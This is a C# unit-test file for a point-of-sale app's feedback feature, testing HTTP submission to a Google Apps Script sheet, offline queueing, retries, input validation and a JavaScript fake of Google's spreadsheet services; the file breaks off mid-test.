using System.IO;
using System.Net;
using System.Net.Http;
using System.Net.Sockets;
using System.Text;
using System.Text.Json;
using System.Windows.Input;
using Jint;
using Jint.Native;
using Microsoft.Extensions.DependencyInjection;
using Microsoft.Extensions.Hosting;
using Microsoft.Extensions.Logging.Abstractions;
using Microsoft.Extensions.Options;
using ShmeshPOS.Infrastructure;
using ShmeshPOS.Models;
using ShmeshPOS.Services;
using ShmeshPOS.ViewModels;
using Options = Microsoft.Extensions.Options.Options;

namespace ShmeshPOS.Tests;

// ---- Stand-ins shared by the feedback tests ------------------------------------------------------

/// <summary>The internet, as each test wants it: answers, or fails like a register that is offline.</summary>
internal sealed class FakeWeb(Func<string, HttpResponseMessage> respond) : HttpMessageHandler
{
    public List<(HttpMethod Method, Uri Address, string Body)> Requests { get; } = [];

    public static HttpResponseMessage Answer(string body, HttpStatusCode status = HttpStatusCode.OK) =>
        new(status) { Content = new StringContent(body, Encoding.UTF8, "application/json") };

    public static FakeWeb Offline() => new(_ => throw new HttpRequestException("No such host is known."));

    protected override async Task<HttpResponseMessage> SendAsync(HttpRequestMessage request, CancellationToken cancellationToken)
    {
        var body = request.Content is null ? "" : await request.Content.ReadAsStringAsync(cancellationToken);
        Requests.Add((request.Method, request.RequestUri!, body));
        return respond(body);
    }
}

/// <summary>Only the receipt heading is asked for by the feedback service.</summary>
internal sealed class ReceiptHeadingOnly(params string[] heading) : ISettingsService
{
    public bool Fails { get; set; }

    public Task<ReceiptSettings> GetReceiptSettingsAsync(CancellationToken cancellationToken = default) =>
        Fails ? throw new InvalidOperationException("the database is not answering") : Task.FromResult(new ReceiptSettings(heading, []));

    public Task SaveReceiptSettingsAsync(ReceiptSettings settings, CancellationToken cancellationToken = default) => throw new NotSupportedException();
    public Task<TerminalPrintSettings> GetPrintSettingsAsync(string terminal, CancellationToken cancellationToken = default) => throw new NotSupportedException();
    public Task SavePrintSettingsAsync(string terminal, TerminalPrintSettings settings, CancellationToken cancellationToken = default) => throw new NotSupportedException();
    public Task<CardTerminalSettings> GetCardTerminalSettingsAsync(string terminal, CancellationToken cancellationToken = default) => throw new NotSupportedException();
    public Task SaveCardTerminalSettingsAsync(string terminal, CardTerminalSettings settings, CancellationToken cancellationToken = default) => throw new NotSupportedException();
    public Task<decimal> GetDefaultCreditLimitAsync(CancellationToken cancellationToken = default) => throw new NotSupportedException();
    public Task SaveDefaultCreditLimitAsync(decimal limit, CancellationToken cancellationToken = default) => throw new NotSupportedException();
}

/// <summary>The feedback service for the screens: sends, keeps or fails, as each test sets it up.</summary>
internal sealed class FakeFeedback : IFeedbackService
{
    public bool IsAvailable { get; set; } = true;
    public int WaitingCount { get; set; }

    /// <summary>What <see cref="SubmitAsync"/> answers: sent now (true) or kept for later (false).</summary>
    public bool SendsNow { get; set; } = true;
    public Exception? Failure { get; set; }

    /// <summary>Set to make the send wait, like a slow connection, until the test lets it finish.</summary>
    public TaskCompletionSource? Gate { get; set; }

    public List<(FeedbackKind Kind, string Message, string Phone, string Email)> Submitted { get; } = [];
    public int Resends;

    public async Task<bool> SubmitAsync(FeedbackKind kind, string message, string phone, string email, CancellationToken cancellationToken = default)
    {
        Submitted.Add((kind, message, phone, email));
        if (Gate is not null) await Gate.Task;
        if (Failure is not null) throw Failure;
        return SendsNow;
    }

    public Task<int> SendWaitingAsync(CancellationToken cancellationToken = default)
    {
        Interlocked.Increment(ref Resends);
        return Task.FromResult(0);
    }
}

/// <summary>
/// The real script from scripts\feedback-sheet\Code.gs, run by a JavaScript engine against a stand-in for
/// Google's spreadsheet, lock, properties and answer services. It proves what the script itself does with a
/// request; it cannot prove how Google's own services behave.
/// </summary>
internal sealed class FakeGoogleSheet
{
    private const string Google = """
        var __sheets = {}, __props = {}, __log = [], __locked = false, __lockBusy = false, __releases = 0, __flushes = 0;
        var __active = true, __today = null, __failAppend = false;
        var __toasts = [], __cache = {}, __clock = 0, __noCache = false, __failDelete = false;

        function __Range(sheet, row, column, rows, columns) { this.sheet = sheet; this.row = row; this.column = column; this.rows = rows; this.columns = columns; }
        __Range.prototype.setValues = function (values) {
          if (this.row > 1 && !__locked) throw new Error('a row was changed without holding the lock');
          for (var i = 0; i < values.length; i++) {
            while (this.sheet.cells.length < this.row + i) this.sheet.cells.push([]);
            // Only the cells of the range are written; what is to the left and right of it stays.
            var cells = this.sheet.cells[this.row - 1 + i];
            for (var j = 0; j < values[i].length; j++) cells[this.column - 1 + j] = values[i][j];
          }
          return this;
        };
        __Range.prototype.getValues = function () {
          var values = [];
          for (var i = 0; i < this.rows; i++) {
            var cells = this.sheet.cells[this.row - 1 + i] || [], line = [];
            for (var j = 0; j < this.columns; j++) line.push(cells[this.column - 1 + j] === undefined ? '' : cells[this.column - 1 + j]);
            values.push(line);
          }
          return values;
        };
        __Range.prototype.getRow = function () { return this.row; };
        __Range.prototype.getColumn = function () { return this.column; };
        __Range.prototype.getNumRows = function () { return this.rows; };
        __Range.prototype.getNumColumns = function () { return this.columns; };
        __Range.prototype.getSheet = function () { return this.sheet; };
        __Range.prototype.getValue = function () { return this.getValues()[0][0]; };
        __Range.prototype.setValue = function (value) { (this.sheet.cells[this.row - 1] = this.sheet.cells[this.row - 1] || [])[this.column - 1] = value; return this; };
        // A tick box shows what is in its cell: an empty cell becomes an unticked box.
        __Range.prototype.insertCheckboxes = function () {
          for (var i = 0; i < this.rows; i++) {
            var cells = this.sheet.cells[this.row - 1 + i];
            if (cells[this.column - 1] !== true) cells[this.column - 1] = false;
            this.sheet.boxes++;
          }
          return this;
        };
        __Range.prototype.setFontWeight = function () { return this; };
        __Range.prototype.setNumberFormat = function (format) { this.sheet.formats.push(format); return this; };
        __Range.prototype.setWrap = function () { return this; };
        __Range.prototype.createTextFinder = function (text) {
          var range = this, entire = false, wanted = String(text).toLowerCase();
          return {
            matchEntireCell: function (yes) { entire = yes; return this; },
            findNext: function () {
              for (var i = 0; i < range.rows; i++) for (var j = 0; j < range.columns; j++) {
                var cell = (range.sheet.cells[range.row - 1 + i] || [])[range.column - 1 + j];
                var shown = cell === undefined || cell === null ? '' : String(cell).toLowerCase();
                if (entire ? shown === wanted : shown.indexOf(wanted) >= 0) return { getRow: (function (at) { return function () { return at; }; })(range.row + i) };
              }
              return null;
            }
          };
        };

        function __Sheet(name) { this.name = name; this.cells = []; this.formats = []; this.frozen = 0; this.boxes = 0; }
        __Sheet.prototype.getName = function () { return this.name; };
        __Sheet.prototype.getLastRow = function () { return this.cells.length; };
        __Sheet.prototype.insertColumnBefore = function (column) {
          for (var i = 0; i < this.cells.length; i++) this.cells[i].splice(column - 1, 0, '');
          return this;
        };
        __Sheet.prototype.deleteRow = function (row) {
          if (!__locked) throw new Error('a row was deleted without holding the lock');
          if (row < 2 || row > this.cells.length) throw new Error('there is no such row');
          if (__failDelete) throw new Error('Service Spreadsheets failed');
          this.cells.splice(row - 1, 1);
          return this;
        };
        __Sheet.prototype.appendRow = function (row) {
          if (!__locked) throw new Error('a row was added without holding the lock');
          if (__failAppend) throw new Error('Service Spreadsheets failed');
          this.cells.push(row.slice());
          return this;
        };
        __Sheet.prototype.getRange = function (row, column, rows, columns) {
          return typeof row === 'string' ? new __Range(this, 1, 1, 0, 0) : new __Range(this, row, column, rows === undefined ? 1 : rows, columns === undefined ? 1 : columns);
        };
        __Sheet.prototype.setFrozenRows = function (rows) { this.frozen = rows; };
        __Sheet.prototype.setColumnWidth = function () { return this; };

        var __book = {
          getId: function () { return 'BOOK'; },
          getSheetByName: function (name) { return __sheets[name] || null; },
          insertSheet: function (name) { return __sheets[name] = new __Sheet(name); },
          toast: function (text, title, seconds) { __toasts.push((title ? title + ': ' : '') + String(text)); }
        };
        // What a script may keep for a number of seconds; __clock is the time, in seconds, moved on by the tests.
        var CacheService = { getScriptCache: function () {
          if (__noCache) throw new Error('Cache service is not available.');
          return {
            get: function (key) { var kept = __cache[key]; return kept && kept.until > __clock ? kept.value : null; },
            put: function (key, value, seconds) { __cache[key] = { value: String(value), until: __clock + seconds }; },
            remove: function (key) { delete __cache[key]; }
          };
        } };
        // What Google does when someone ticks the box in column A of this row.
        function __tick(tab, row) {
          var sheet = __sheets[tab];
          sheet.cells[row - 1][0] = true;
          onEdit({ range: new __Range(sheet, row, 1, 1, 1), value: 'TRUE' });
        }
        var SpreadsheetApp = {
          getActiveSpreadsheet: function () { return __active ? __book : null; },
          // A script that waits for an answer here is stopped by Google ("Error resuming script execution").
          getUi: function () { throw new Error('the script must not ask a question while a cell is being edited'); },
          openById: function (id) { if (id !== 'BOOK') throw new Error('no such spreadsheet'); return __book; },
          flush: function () { __flushes++; }
        };
        var LockService = { getScriptLock: function () { return {
          tryLock: function () { if (__lockBusy) return false; __locked = true; return true; },
          releaseLock: function () { __locked = false; __releases++; }
        }; } };
        var PropertiesService = { getScriptProperties: function () { return {
          getProperty: function (key) { return Object.prototype.hasOwnProperty.call(__props, key) ? __props[key] : null; },
          setProperty: function (key, value) { __props[key] = String(value); return this; }
        }; } };
        var ContentService = {
          MimeType: { JSON: 'JSON' },
          createTextOutput: function (text) { return { mime: null, setMimeType: function (mime) { this.mime = mime; return this; }, getContent: function () { return text; } }; }
        };
        var Utilities = { formatDate: function (date) { return __today || date.toISOString().substring(0, 10); } };
        var Session = { getScriptTimeZone: function () { return 'Etc/UTC'; } };
        var console = { error: function (e) { __log.push(String(e)); }, warn: function (e) { __log.push(String(e)); }, log: function () { } };
        """;

    private readonly Engine _engine = new();

    public FakeGoogleSheet()
    {
        _engine.Execute(Google);
        _engine.Execute(File.ReadAllText(ScriptPath()));
    }

    internal static string ScriptPath()
    {
        var root = new DirectoryInfo(AppContext.BaseDirectory);
        while (root is not null && !File.Exists(Path.Combine(root.FullName, "ShmeshPOS.sln"))) root = root.Parent;
        Assert.NotNull(root);
        return Path.Combine(root.FullName, "scripts", "feedback-sheet", "Code.gs");
    }

    /// <summary>What the web app answers to this POST body.</summary>
    public string Post(string? body)
    {
        _engine.SetValue("__body", body is null ? JsValue.Null : new JsString(body));
        return _engine.Evaluate(
            "(function () { var out = doPost(__body === null ? {} : { postData: { contents: __body, type: 'application/json', length: __body.length } });" +
            " if (out.mime !== 'JSON') throw new Error('the answer is not marked as JSON'); return out.getContent(); })()").AsString();
    }

    public string Get() => _engine.Evaluate("doGet().getContent()").AsString();

    public void Run(string script) => _engine.Execute(script);

    public string Text(string expression) => _engine.Evaluate($"String({expression})").AsString();

    /// <summary>
    /// Every row of the "Feedback" tab, headings first; dates as ISO text. What a POS sent starts in column B:
    /// column A, the "Delete" tick box, is left out here (see <see cref="Cells"/> for the tab as it is).
    /// </summary>
    public string[][] Rows => Data("Feedback");

    /// <summary>Every row of the "Registrations" tab from column B on, headings first; dates as ISO text, numbers as text.</summary>
    public string[][] Registrations => Data("Registrations");

    private string[][] Data(string tab)
    {
        var cells = Cells(tab);
        return cells.Length > 0 && cells[0][0] == "Delete" ? cells.Select(row => row[1..]).ToArray() : cells;
    }

    /// <summary>A tab exactly as it is, column A included; a tick box is "true" or "false".</summary>
    public string[][] Cells(string tab) =>
        JsonSerializer.Deserialize<string[][]>(_engine.Evaluate(
            "JSON.stringify((__sheets['" + tab + "'] || { cells: [] }).cells.map(function (row) { return row.map(function (cell) {" +
            " return typeof cell === 'number' || typeof cell === 'boolean' ? String(cell) : cell === undefined || cell === null ? '' : cell; }); }))").AsString())!;

    /// <summary>Someone ticks the "Delete" box of this row (the headings are row 1) in the sheet.</summary>
    public void Tick(string tab, int row) => _engine.Execute($"__tick('{tab}', {row});");

    /// <summary>As the internet: every request is handed to the script.</summary>
    public FakeWeb AsWeb() => new(body => FakeWeb.Answer(Post(body)));
}

// ---- The POS side: keeping and sending -----------------------------------------------------------

public class FeedbackServiceTests : IDisposable
{
    private const string Address = "https://script.example/macros/s/abc/exec";
    private const string Phone = "718-555-0100";
    private const string Email = "leah@example.com";
    private readonly string _folder = Path.Combine(Path.GetTempPath(), "shmeshpos-feedback-" + Guid.NewGuid().ToString("N"));
    private readonly SessionService _session = new();
    private readonly ShiftedClock _clock = new();

    public FeedbackServiceTests() =>
        _session.SignIn(new User { Id = 7, Username = "leah", DisplayName = "Leah K", PinHash = "x", Role = UserRole.Cashier });

    public void Dispose()
    {
        if (Directory.Exists(_folder)) Directory.Delete(_folder, recursive: true);
    }

    private FeedbackService Service(HttpMessageHandler web, string url = Address, ISettingsService? settings = null, string storeInFile = "Shmesh POS") =>
        new(new HttpClient(web), _session, settings ?? new ReceiptHeadingOnly("Corner Canteen", "12 Main Street"),
            Options.Create(new PosOptions { StoreName = storeInFile, TerminalName = "FRONT-1" }),
            Options.Create(new FeedbackOptions { Url = url }), _clock, NullLogger<FeedbackService>.Instance, _folder);

    private string[] Waiting => Directory.Exists(_folder) ? Directory.GetFiles(_folder, "*.json") : [];

    [Fact]
    public async Task Feedback_goes_out_with_the_store_register_user_and_version_and_nothing_else()
    {
        var web = new FakeWeb(_ => FakeWeb.Answer("""{"ok":true}"""));
        var service = Service(web);

        Assert.True(await service.SubmitAsync(FeedbackKind.Idea, "  A button for the last receipt\r\nwould save time.  ", " (718) 555-0100 ", " Leah.K@Example.com "));

        var (method, address, body) = Assert.Single(web.Requests);
        Assert.Equal(HttpMethod.Post, method);
        Assert.Equal(Address, address.ToString());
        var sent = JsonSerializer.Deserialize<Dictionary<string, string>>(body)!;
        Assert.Equal(["app", "email", "id", "kind", "message", "phone", "register", "store", "user", "version", "written"], sent.Keys.Order());
        Assert.Equal("ShmeshPOS", sent["app"]);
        Assert.Equal("Corner Canteen", sent["store"]); // the first line the store prints on its receipts
        Assert.Equal("FRONT-1", sent["register"]);
        Assert.Equal("Leah K", sent["user"]);
        Assert.Equal(typeof(FeedbackService).Assembly.GetName().Version!.ToString(3), sent["version"]);
        Assert.Equal("Idea", sent["kind"]);
        Assert.Equal("A button for the last receipt\nwould save time.", sent["message"]);
        Assert.Equal("(718) 555-0100", sent["phone"]);
        Assert.Equal("Leah.K@Example.com", sent["email"]);
        Assert.Matches("^[0-9a-f]{32}$", sent["id"]);
        Assert.Matches(@"^\d{4}-\d\d-\d\dT\d\d:\d\d:\d\dZ$", sent["written"]);

        Assert.Empty(Waiting); // the sheet has it; nothing is left on the register
        Assert.Equal(0, service.WaitingCount);
    }

    [Fact]
    public async Task The_store_name_falls_back_to_the_settings_file_and_feedback_is_still_sent_when_it_cannot_be_read()
    {
        var web = new FakeWeb(_ => FakeWeb.Answer("""{"ok":true}"""));

        // Receipts still carry the name the POS starts with: the name in this register's settings file says more.
        await Service(web, settings: new ReceiptHeadingOnly("Shmesh POS"), storeInFile: "Hilltop Grocery").SubmitAsync(FeedbackKind.Other, "one", Phone, Email);
        // The database is not answering: the feedback is about exactly that, and must still go out.
        await Service(web, settings: new ReceiptHeadingOnly { Fails = true }, storeInFile: "Hilltop Grocery").SubmitAsync(FeedbackKind.Problem, "two", Phone, Email);
        // Nothing better is known anywhere.
        await Service(web, settings: new ReceiptHeadingOnly()).SubmitAsync(FeedbackKind.Other, "three", Phone, Email);

        var stores = web.Requests.Select(r => JsonSerializer.Deserialize<Dictionary<string, string>>(r.Body)!["store"]);
        Assert.Equal(["Hilltop Grocery", "Hilltop Grocery", "Shmesh POS"], stores);
    }

    [Fact]
    public async Task Without_internet_feedback_is_kept_on_the_register_and_sent_later_oldest_first()
    {
        var offline = Service(FakeWeb.Offline());
        Assert.False(await offline.SubmitAsync(FeedbackKind.Problem, "first", Phone, Email));
        _clock.Ahead = TimeSpan.FromMinutes(5);
        Assert.False(await offline.SubmitAsync(FeedbackKind.Idea, "second", Phone, Email));
        Assert.Equal(2, offline.WaitingCount);
        Assert.Equal(0, await offline.SendWaitingAsync()); // still offline: both stay
        Assert.Equal(2, Waiting.Length);

        // The POS was restarted in between: what is waiting is found again from the files.
        var web = new FakeWeb(_ => FakeWeb.Answer("""{"ok":true}"""));
        var online = Service(web);
        Assert.Equal(2, online.WaitingCount);
        Assert.Equal(2, await online.SendWaitingAsync());

        var sent = web.Requests.Select(r => JsonSerializer.Deserialize<Dictionary<string, string>>(r.Body)!).ToList();
        Assert.Equal(["first", "second"], sent.Select(s => s["message"]));
        Assert.Equal("Leah K", sent[0]["user"]); // who wrote it, not who happens to be logged in when it goes out
        Assert.True(DateTime.Parse(sent[0]["written"]) < DateTime.Parse(sent[1]["written"])); // when it was written, not when it was sent
        Assert.Empty(Waiting);
        Assert.Equal(0, await online.SendWaitingAsync()); // nothing is ever sent twice
        Assert.Equal(2, web.Requests.Count);
    }

    [Fact]
    public async Task Only_the_sheets_own_answer_counts_as_sent()
    {
        // A Google sign-in page, an error page and a timeout all mean the row is not in the sheet.
        var answers = new Queue<Func<HttpResponseMessage>>([
            () => FakeWeb.Answer("<html><body>Sign in to continue</body></html>"),
            () => FakeWeb.Answer("Service unavailable", HttpStatusCode.ServiceUnavailable),
            () => throw new TaskCanceledException("The request timed out."),
            () => FakeWeb.Answer("""{"ok":false,"retry":true,"error":"the limit for one day has been reached"}"""),
            () => FakeWeb.Answer("""{"ok":"yes"}"""),
            () => FakeWeb.Answer("""{"ok":true}"""),
        ]);
        var web = new FakeWeb(_ => answers.Dequeue()());
        var service = Service(web);

        Assert.False(await service.SubmitAsync(FeedbackKind.Problem, "The drawer does not open.", Phone, Email));
        for (var attempt = 0; attempt < 4; attempt++)
        {
            Assert.Equal(0, await service.SendWaitingAsync());
            Assert.Single(Waiting);
        }
        Assert.Equal(1, await service.SendWaitingAsync());
        Assert.Empty(Waiting);

        // Every attempt carried the same id, so the sheet can tell that it is the same feedback.
        Assert.Single(web.Requests.Select(r => JsonSerializer.Deserialize<Dictionary<string, string>>(r.Body)!["id"]).Distinct());
        Assert.Equal(6, web.Requests.Count);
    }

    [Fact]
    public async Task Feedback_the_sheet_will_never_take_is_not_kept_and_the_writer_is_told()
    {
        var service = Service(new FakeWeb(_ => FakeWeb.Answer("""{"ok":false,"retry":false,"error":"not a feedback message"}""")));

        var refused = await Assert.ThrowsAsync<PosException>(() => service.SubmitAsync(FeedbackKind.Other, "hello", Phone, Email));
        Assert.Contains("was not sent", refused.Message);
        Assert.Empty(Waiting);
    }

    [Fact]
    public async Task Feedback_must_be_written_fit_the_limits_and_come_from_someone_who_is_logged_in()
    {
        var web = new FakeWeb(_ => FakeWeb.Answer("""{"ok":true}"""));
        var service = Service(web);

        Assert.Contains("Write your feedback first", (await Assert.ThrowsAsync<PosException>(() => service.SubmitAsync(FeedbackKind.Idea, " \r\n ", Phone, Email))).Message);
        Assert.Contains("too long", (await Assert.ThrowsAsync<PosException>(
            () => service.SubmitAsync(FeedbackKind.Idea, new string('x', FeedbackService.MaxMessageLength + 1), Phone, Email))).Message);

        // The phone number and the e-mail address are both a must: without them nothing is kept or sent.
        Assert.Contains("Enter your phone number", (await Assert.ThrowsAsync<PosException>(() => service.SubmitAsync(FeedbackKind.Idea, "fine", "  ", Email))).Message);
        Assert.Contains("does not look complete", (await Assert.ThrowsAsync<PosException>(() => service.SubmitAsync(FeedbackKind.Idea, "fine", "555-01", Email))).Message);
        Assert.Contains("cannot be a real one", (await Assert.ThrowsAsync<PosException>(() => service.SubmitAsync(FeedbackKind.Idea, "fine", "1212121212", Email))).Message);
        Assert.Contains("only the phone number", (await Assert.ThrowsAsync<PosException>(() => service.SubmitAsync(FeedbackKind.Idea, "fine", "call the store", Email))).Message);
        Assert.Contains("Enter your e-mail address", (await Assert.ThrowsAsync<PosException>(() => service.SubmitAsync(FeedbackKind.Idea, "fine", Phone, ""))).Message);
        Assert.Contains("does not look right", (await Assert.ThrowsAsync<PosException>(() => service.SubmitAsync(FeedbackKind.Idea, "fine", Phone, "leah at example.com"))).Message);
        Assert.Empty(web.Requests);
        Assert.Empty(Waiting);


        // Exactly at the limit is fine; line breaks count as one character each, however Windows stores them.
        Assert.True(await service.SubmitAsync(FeedbackKind.Idea, string.Concat(Enumerable.Repeat("x\r\n", 999)) + "xx", Phone, Email));
        Assert.Equal(FeedbackService.MaxMessageLength, JsonSerializer.Deserialize<Dictionary<string, string>>(web.Requests[^1].Body)!["message"].Length);

        _session.SignOut();
        Assert.Contains("Log in", (await Assert.ThrowsAsync<PosException>(() => service.SubmitAsync(FeedbackKind.Idea, "fine", Phone, Email))).Message);

        Assert.Single(web.Requests);
        Assert.Empty(Waiting);
    }

    [Theory]
    [InlineData("")]
    [InlineData("   ")]
    [InlineData("not an address")]
    [InlineData("http://script.example/macros/s/abc/exec")] // not encrypted: the user's words would travel in the open
    [InlineData("ftp://script.example/feedback")]
    public async Task Without_a_safe_address_feedback_is_not_offered_and_nothing_is_sent(string url)
    {
        var web = new FakeWeb(_ => FakeWeb.Answer("""{"ok":true}"""));
        var service = Service(web, url);

        Assert.False(service.IsAvailable);
        await Assert.ThrowsAsync<PosException>(() => service.SubmitAsync(FeedbackKind.Idea, "hello", Phone, Email));
        Assert.Equal(0, await service.SendWaitingAsync());
        Assert.Empty(web.Requests);
        Assert.Empty(Waiting);
    }

    [Fact]
    public async Task The_dates_are_the_same_whatever_calendar_Windows_is_set_to()
    {
        var before = System.Globalization.CultureInfo.CurrentCulture;
        System.Globalization.CultureInfo.CurrentCulture = new System.Globalization.CultureInfo("th-TH"); // Buddhist calendar: the year 2569
        try
        {
            Assert.False(await Service(FakeWeb.Offline()).SubmitAsync(FeedbackKind.Idea, "hello", Phone, Email));
            Assert.StartsWith(DateTime.UtcNow.Year.ToString(System.Globalization.CultureInfo.InvariantCulture), Path.GetFileName(Assert.Single(Waiting)));

            var web = new FakeWeb(_ => FakeWeb.Answer("""{"ok":true}"""));
            Assert.Equal(1, await Service(web).SendWaitingAsync());
            var written = JsonSerializer.Deserialize<Dictionary<string, string>>(web.Requests[0].Body)!["written"];
            Assert.StartsWith(DateTime.UtcNow.Year.ToString(System.Globalization.CultureInfo.InvariantCulture) + "-", written);
        }
        finally
        {
            System.Globalization.CultureInfo.CurrentCulture = before;
        }
    }

    [Theory]
    [InlineData("718-555-0100", PhoneFault.None)]
    [InlineData("(718) 555-0100", PhoneFault.None)]
    [InlineData("  7185550100  ", PhoneFault.None)]
    [InlineData("1-718-555-0100", PhoneFault.None)]              // with the 1 that is dialled first
    [InlineData("+1 (646) 555-0100", PhoneFault.None)]
    [InlineData("718.555.0100 x12", PhoneFault.None)]
    [InlineData("718-555-0100 ext. 12", PhoneFault.None)]
    [InlineData("718-555-0100 EXT 12", PhoneFault.None)]
    [InlineData("718-555-0100 #12", PhoneFault.None)]
    [InlineData("800-222-2222", PhoneFault.None)]                // many of one digit, and still a number someone can have
    [InlineData("212-222-1212", PhoneFault.None)]
    [InlineData("+972 50-555-0100", PhoneFault.None)]            // another country: + and the country code
    [InlineData("+44 20 7946 0958", PhoneFault.None)]
    [InlineData("", PhoneFault.Missing)]
    [InlineData("   ", PhoneFault.Missing)]
    [InlineData("555-01", PhoneFault.Incomplete)]                // not a whole number
    [InlineData("5550100", PhoneFault.Incomplete)]               // no area code
    [InlineData("718-555-010", PhoneFault.Incomplete)]
    [InlineData("+1 718 555 010", PhoneFault.Incomplete)]
    [InlineData("+972 50", PhoneFault.Incomplete)]
    [InlineData("call the store", PhoneFault.NotANumber)]
    [InlineData("718-555-0100 ask for Leah", PhoneFault.NotANumber)] // the number only
    [InlineData("718-555-0100 x", PhoneFault.NotANumber)]        // an extension is digits
    [InlineData("718+555+0100", PhoneFault.NotANumber)]          // a + belongs in front
    [InlineData("( ) -", PhoneFault.NotANumber)]
    [InlineData("718-555-0100 or 718-555-0101 or 9", PhoneFault.NotANumber)] // more than fits in the box
    [InlineData("1212121212", PhoneFault.NotReal)]               // what was sent to show that the form took anything
    [InlineData("121-212-1212", PhoneFault.NotReal)]
    [InlineData("000-000-0000", PhoneFault.NotReal)]
    [InlineData("123-456-7890", PhoneFault.NotReal)]             // no area code starts with 1
    [InlineData("018-555-0100", PhoneFault.NotReal)]             // or with 0
    [InlineData("718-155-0100", PhoneFault.NotReal)]             // and neither do the three digits after it
    [InlineData("718-055-0100", PhoneFault.NotReal)]
    [InlineData("911-555-0100", PhoneFault.NotReal)]             // 911 and 411 are services, not area codes
    [InlineData("411-555-0100", PhoneFault.NotReal)]
    [InlineData("222-222-2222", PhoneFault.NotReal)]             // one digit over and over
    [InlineData("999 999 9999", PhoneFault.NotReal)]
    [InlineData("232-323-2323", PhoneFault.NotReal)]             // one pair over and over
    [InlineData("1-222-222-2222", PhoneFault.NotReal)]
    [InlineData("+1 121 212 1212", PhoneFault.NotReal)]          // after +1 the same rules hold
    [InlineData("+1 718 555 0100 0", PhoneFault.NotReal)]
    [InlineData("050-555-0100", PhoneFault.NotReal)]             // a number of another country needs its + and country code
    [InlineData("972505550100", PhoneFault.NotReal)]
    [InlineData("2-718-555-0100", PhoneFault.NotReal)]           // eleven digits start with 1 or are not a US number
    [InlineData("1234567890123456", PhoneFault.NotReal)]         // no phone number is that long
    [InlineData("+0 718 555 0100", PhoneFault.NotReal)]          // no country code starts with 0
    [InlineData("+999999999", PhoneFault.NotReal)]
    [InlineData("+1234567890123456", PhoneFault.NotReal)]
    public void A_phone_number_must_be_one_that_a_telephone_can_have(string phone, PhoneFault fault)
    {
        Assert.Equal(fault, FeedbackService.CheckPhone(phone));
        Assert.Equal(fault == PhoneFault.None, FeedbackService.IsPhone(phone));
    }

    [Fact]
    public void Every_number_the_plan_allows_is_accepted_however_it_is_written()
    {
        // The rule must never keep out a number someone really has: every area code and exchange that starts
        // with 2 to 9 (other than the service codes as an area code) goes through, in each way of writing it.
        for (var area = 200; area <= 999; area++)
        {
            for (var exchange = 200; exchange <= 999; exchange += 37)
            {
                var service = area % 100 == 11;
                var expected = service ? PhoneFault.NotReal : PhoneFault.None;
                Assert.Equal(expected, FeedbackService.CheckPhone($"{area}-{exchange}-0147"));
                Assert.Equal(expected, FeedbackService.CheckPhone($"({area}) {exchange}-0147"));
                Assert.Equal(expected, FeedbackService.CheckPhone($"1{area}{exchange}0147"));
                Assert.Equal(expected, FeedbackService.CheckPhone($"+1 {area} {exchange} 0147 x9"));
            }
        }
    }

    [Theory]
    [InlineData("leah@example.com", true)]
    [InlineData("l.k+pos@mail.example.co.il", true)]
    [InlineData("  leah@example.com  ", true)]
    [InlineData("", false)]
    [InlineData("leah", false)]
    [InlineData("leah@", false)]
    [InlineData("@example.com", false)]
    [InlineData("leah@example", false)]                 // no dot after the @
    [InlineData("leah@example..com", false)]
    [InlineData("leah k@example.com", false)]
    [InlineData("leah@exam ple.com", false)]
    [InlineData("leah@@example.com", false)]
    public void An_e_mail_address_has_a_name_an_at_sign_and_a_domain_with_a_dot(string email, bool accepted) =>
        Assert.Equal(accepted, FeedbackService.IsEmail(email));

    [Fact]
    public async Task A_register_that_never_gets_through_does_not_pile_up_feedback_without_end()
    {
        var service = Service(FakeWeb.Offline());
        for (var i = 0; i < FeedbackService.MaxWaiting; i++)
        {
            _clock.Ahead = TimeSpan.FromSeconds(i);
            Assert.False(await service.SubmitAsync(FeedbackKind.Other, $"number {i}", Phone, Email));
        }

        var full = await Assert.ThrowsAsync<PosException>(() => service.SubmitAsync(FeedbackKind.Other, "one too many", Phone, Email));
        Assert.Contains("not getting through", full.Message);
        Assert.Equal(FeedbackService.MaxWaiting, Waiting.Length);
    }

    [Fact]
    public async Task A_damaged_file_is_set_aside_and_does_not_hold_up_the_feedback_behind_it()
    {
        var offline = Service(FakeWeb.Offline());
        _clock.Ahead = TimeSpan.FromMinutes(1);
        Assert.False(await offline.SubmitAsync(FeedbackKind.Idea, "good", Phone, Email));
        File.WriteAllText(Path.Combine(_folder, "20000101000000000-damaged.json"), "{ this is not what the POS wrote");
        File.WriteAllText(Path.Combine(_folder, "20000101000000001-half.json.partial"), "{"); // the POS stopped while writing: never sent

        var web = new FakeWeb(_ => FakeWeb.Answer("""{"ok":true}"""));
        Assert.Equal(1, await Service(web).SendWaitingAsync());

        Assert.Equal("good", JsonSerializer.Deserialize<Dictionary<string, string>>(Assert.Single(web.Requests).Body)!["message"]);
        Assert.Empty(Waiting);
        Assert.Single(Directory.GetFiles(_folder, "*.unreadable"));
    }

    [Fact]
    public async Task The_screen_and_the_background_sender_never_send_the_same_feedback_twice()
    {
        var gate = new TaskCompletionSource();
        var requests = 0;
        var web = new FakeWeb(_ =>
        {
            Interlocked.Increment(ref requests);
            gate.Task.Wait();
            return FakeWeb.Answer("""{"ok":true}""");
        });
        var service = Service(web);

        var fromScreen = Task.Run(() => service.SubmitAsync(FeedbackKind.Idea, "once", Phone, Email));
        while (Volatile.Read(ref requests) == 0) await Task.Delay(10); // the screen's request is on its way
        var fromBackground = Task.Run(() => service.SendWaitingAsync());
        await Task.Delay(100);
        gate.SetResult();

        Assert.True(await fromScreen);
        Assert.Equal(0, await fromBackground); // it found the file gone, and does not claim to have sent it
        Assert.Equal(1, requests);
        Assert.Empty(Waiting);
    }

    /// <summary>
    /// Google's web apps answer a POST with a redirect to another address that holds the answer, which has to be
    /// fetched with GET. This runs the real HttpClient against a small local server that behaves that way.
    /// </summary>
    [Fact]
    public async Task The_answer_is_followed_to_where_the_web_app_redirects_it()
    {
        using var listener = new TcpListener(IPAddress.Loopback, 0);
        listener.Start();
        var port = ((IPEndPoint)listener.LocalEndpoint).Port;
        var seen = new List<string>();
        using var stop = new CancellationTokenSource(TimeSpan.FromSeconds(30));

        var server = Task.Run(async () =>
        {
            for (var request = 0; request < 2; request++)
            {
                using var client = await listener.AcceptTcpClientAsync(stop.Token);
                await using var stream = client.GetStream();
                var (head, body) = await ReadRequestAsync(stream, stop.Token);
                seen.Add(head.Split("\r\n")[0] + (body.Length > 0 ? " +body" : ""));
                var answer = head.StartsWith("POST /macros/s/abc/exec ")
